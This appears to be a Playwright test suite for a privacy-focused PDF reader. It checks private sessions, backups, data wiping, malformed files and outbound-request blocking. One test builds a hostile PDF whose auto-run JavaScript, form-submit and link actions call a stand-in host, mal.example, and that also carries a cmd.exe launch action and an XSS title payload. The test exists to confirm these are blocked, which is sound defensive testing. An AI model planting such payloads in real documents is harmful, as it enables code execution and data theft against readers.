import { readFileSync, writeFileSync } from 'node:fs';
import { test, expect, file, add, home, open, stored, watch, fresh, SECRET } from './kit.mjs';

const books = (page) => page.locator('.shelves [data-id]');
const openPrivacy = async (page) => { await page.getByRole('button', { name: 'Configurações' }).click(); await page.getByRole('button', { name: 'Privacy & Storage' }).click(); await expect(page.locator('dialog.privacy')).toBeVisible(); };

test('sessão privada não deixa nada guardado', async ({ page, context }) => {
  const net = watch(context, [SECRET, 'Nome-Sigiloso']);
  await page.goto('/');
  await expect(page.locator('.welcome')).toBeVisible();
  const before = await stored(page);
  await add(page, file('Nome-Sigiloso.pdf', { pages: 2 }), '#private');
  await expect(page).toHaveTitle(/^Sessão privada/);
  expect(page.url()).toMatch(/#\/privada$/);
  await expect(page.locator('.unkept')).toBeVisible();
  await page.keyboard.press('m');
  await page.waitForTimeout(400);
  await page.keyboard.press('ArrowRight');
  await page.waitForTimeout(1200);
  const during = await stored(page);
  await page.locator('[aria-label="Voltar à biblioteca"]').click();
  await expect(page.locator('.welcome')).toBeVisible();
  await page.waitForTimeout(400);
  const after = await stored(page);
  for (const s of [during, after]) {
    for (const k of ['docs', 'files', 'texts', 'notes', 'history', 'capas', 'opfs']) expect(s[k], k).toEqual(before[k]);
    expect(JSON.stringify(s)).not.toMatch(/Sigiloso|secreta|privada/);
  }
  expect(net.leaks()).toEqual([]);
  // Os endereços temporários foram soltos e voltar no histórico não reabre o livro.
  await page.goBack();
  await expect(page.locator('.welcome')).toBeVisible();
});

test('recarregar encerra a sessão privada', async ({ page }) => {
  await page.goto('/');
  await add(page, file('X.pdf'), '#private');
  await page.reload();
  await expect(page.locator('.welcome')).toBeVisible();
});

test('backup e restauração em outro navegador', async ({ page, playwright, browser, browserName }, info) => {
  await page.goto('/');
  const f = file('Livro: um/dois.pdf', { pages: 2 });
  await add(page, f);
  await page.keyboard.press('m');
  await page.waitForTimeout(600);
  await home(page);
  await openPrivacy(page);
  const got = page.waitForEvent('download');
  await page.getByRole('button', { name: 'Fazer backup' }).click();
  const path = info.outputPath('b.zip');
  await (await got).saveAs(path);
  const a = await stored(page), other = await fresh({ playwright, browser, browserName }), there = await other.newPage(), net = watch(other);
  await there.goto('http://localhost:4391/');
  await openPrivacy(there);
  await there.locator('dialog.privacy input[type=file]').setInputFiles(path);
  await expect(books(there)).toHaveCount(1, { timeout: 15000 });
  await there.waitForTimeout(2500); // recarrega para aplicar as preferências
  const b = await stored(there);
  for (const k of ['notes', 'history']) expect(b[k], k).toEqual(a[k]);
  expect(b.texts[0].format).toBe(0); // o texto do backup não vale como o do livro: é extraído de novo ao abrir
  expect(b.opfs).toEqual(a.opfs);
  expect(b.docs[0].title).toBe(a.docs[0].title);
  expect(b.capas).toHaveLength(1);
  await open(there);
  await expect(there.locator('.reader')).toBeAttached();
  const c = await stored(there);
  for (const k of ['texts', 'notes']) expect(c[k], k).toEqual(a[k]);
  expect(net.leaks()).toEqual([]);
  // De novo por cima: nada se repete nem se perde.
  await home(there);
  await openPrivacy(there);
  await there.locator('dialog.privacy input[type=file]').setInputFiles(path);
  await expect(there.locator('#toast')).toContainText('já estava aqui');
  await other.close();
});

test('backup danificado é recusado sem tocar na biblioteca', async ({ page }, info) => {
  await page.goto('/');
  await add(page, file('Um.pdf'));
  await home(page);
  const bad = info.outputPath('ruim.zip');
  writeFileSync(bad, 'isto não é um zip');
  await openPrivacy(page);
  await page.locator('dialog.privacy input[type=file]').setInputFiles(bad);
  await expect(page.locator('#toast')).toContainText('não é um backup');
  await expect(books(page)).toHaveCount(1);
});

test('apagar tudo esvazia o navegador', async ({ page }) => {
  await page.goto('/');
  await add(page, file('Um.pdf'));
  await home(page);
  await openPrivacy(page);
  await page.getByRole('button', { name: 'Apagar toda a biblioteca' }).click();
  await page.locator('dialog.ask button.primary').click();
  await expect(page.locator('.welcome')).toBeVisible();
  const s = await stored(page);
  for (const k of ['docs', 'files', 'texts', 'notes', 'history', 'capas', 'opfs']) expect(s[k], k).toEqual([]);
});

test('arquivos malformados não travam nem entram', async ({ page }) => {
  await page.goto('/');
  for (const [name, buffer] of [['vazio.pdf', Buffer.alloc(0)], ['pagina.pdf', Buffer.from('<script>window.furo=1</script>')], ['cortado.pdf', Buffer.from('%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 9 0 R')], ['ruido.pdf', Buffer.concat([Buffer.from('%PDF-1.4\n'), Buffer.alloc(60000, 'x9<>[]/')])]]) {
    await page.locator('#file').setInputFiles({ name, mimeType: 'application/pdf', buffer });
    await expect(page.locator('#toast')).toContainText(name, { timeout: 15000 });
    await expect(page.locator('.working')).toHaveCount(0);
  }
  const s = await stored(page);
  expect(s.docs).toEqual([]); expect(s.opfs).toEqual([]);
});

test('ações, scripts e links de um PDF hostil não saem sozinhos', async ({ page, context }) => {
  const net = watch(context);
  await page.goto('/');
  const link = (n, uri, y) => [n, `<< /Type /Annot /Subtype /Link /Rect [50 ${y} 560 ${y + 20}] /A << /S /URI /URI (${uri}) >> >>`];
  await add(page, file('hostil.pdf', {
    root: '/OpenAction << /S /JavaScript /JS (app.launchURL\\("https://mal.example/js"\\); fetch\\("https://mal.example/f"\\)) >> /AA << /WC << /S /URI /URI (https://mal.example/aa) >> >>',
    page: '/Annots [90 0 R 91 0 R 92 0 R] /AA << /O << /S /SubmitForm /F (https://mal.example/form) >> >>',
    more: [link(90, 'https://mal.example/clique?x=1', 695), link(91, 'javascript:window.furo=1', 600), [92, '<< /Type /Annot /Subtype /Link /Rect [50 500 560 520] /A << /S /Launch /F (cmd.exe) >> >>']],
    info: '/Title (<img src=x onerror=window.furo=1>)',
  }));
  await page.waitForTimeout(1000);
  await page.keyboard.press('m');
  expect(net.leaks()).toEqual([]);
  expect(await page.evaluate(() => window.furo)).toBeUndefined();
  // No modo texto o link existe, mas pergunta antes de abrir.
  await page.evaluate(() => { const s = JSON.parse(localStorage.clareia2 || '{}'); localStorage.clareia2 = JSON.stringify({ ...s, view: 'scroll', immersionSeen: true }); });
  await page.reload();
  const a = page.locator('.reader a.out').first();
  await expect(a).toBeVisible();
  expect(await page.locator('.reader a[href^="javascript"]').count()).toBe(0);
  await a.click();
  await expect(page.locator('dialog.ask')).toContainText('mal.example');
  expect(net.leaks()).toEqual([]);
  await page.locator('dialog.ask button[value=""]').click();
  expect(context.pages().filter((p) => p.url() !== 'about:blank')).toHaveLength(1);
});

test('a política de segurança recusa conexões para fora', async ({ page, problems }) => {
  await page.goto('/');
  const out = await page.evaluate(() => fetch('https://example.com/').then(() => 'saiu', () => 'barrado'));
  expect(out).toBe('barrado');
  problems.length = 0; // a recusa registrada era a esperada
});

test('só vozes instaladas no aparelho leem em voz alta', async ({ page }) => {
  await page.addInitScript(() => {
    window.faladas = [];
    const voice = (name, localService) => ({ name, localService, lang: 'pt-BR', voiceURI: name, default: false });
    speechSynthesis.getVoices = () => (window.soOnline ? [voice('Online', false)] : [voice('Online', false), voice('Local', true)]);
    speechSynthesis.speak = (u) => window.faladas.push(u.escolhida);
    window.SpeechSynthesisUtterance = class { set voice(v) { this.escolhida = v.name; } };
  });
  await page.goto('/');
  await add(page, file('Um.pdf', { text: 'Este livro fala sobre a leitura e o silencio de uma casa' }));
  await page.locator('[aria-label="Ouvir"]').click();
  await expect.poll(() => page.evaluate(() => window.faladas)).toEqual(['Local']);
  await page.locator('[aria-label="Parar de ouvir"]').click();
  await page.evaluate(() => { window.soOnline = true; });
  await page.locator('[aria-label="Ouvir"]').click();
  await expect(page.locator('#toast')).toContainText('enviariam o texto');
  expect(await page.evaluate(() => window.faladas)).toEqual(['Local']);
});

test('o pacote publicado só cita endereços conhecidos', async () => {
  const dir = process.env.WELLREAD_DIST || 'dist', page = readFileSync(`${dir}/index.html`, 'utf8');
  expect(page).not.toMatch(/(src|href)="(https?:)?\/\//);
  expect(page).toContain('Content-Security-Policy');
});
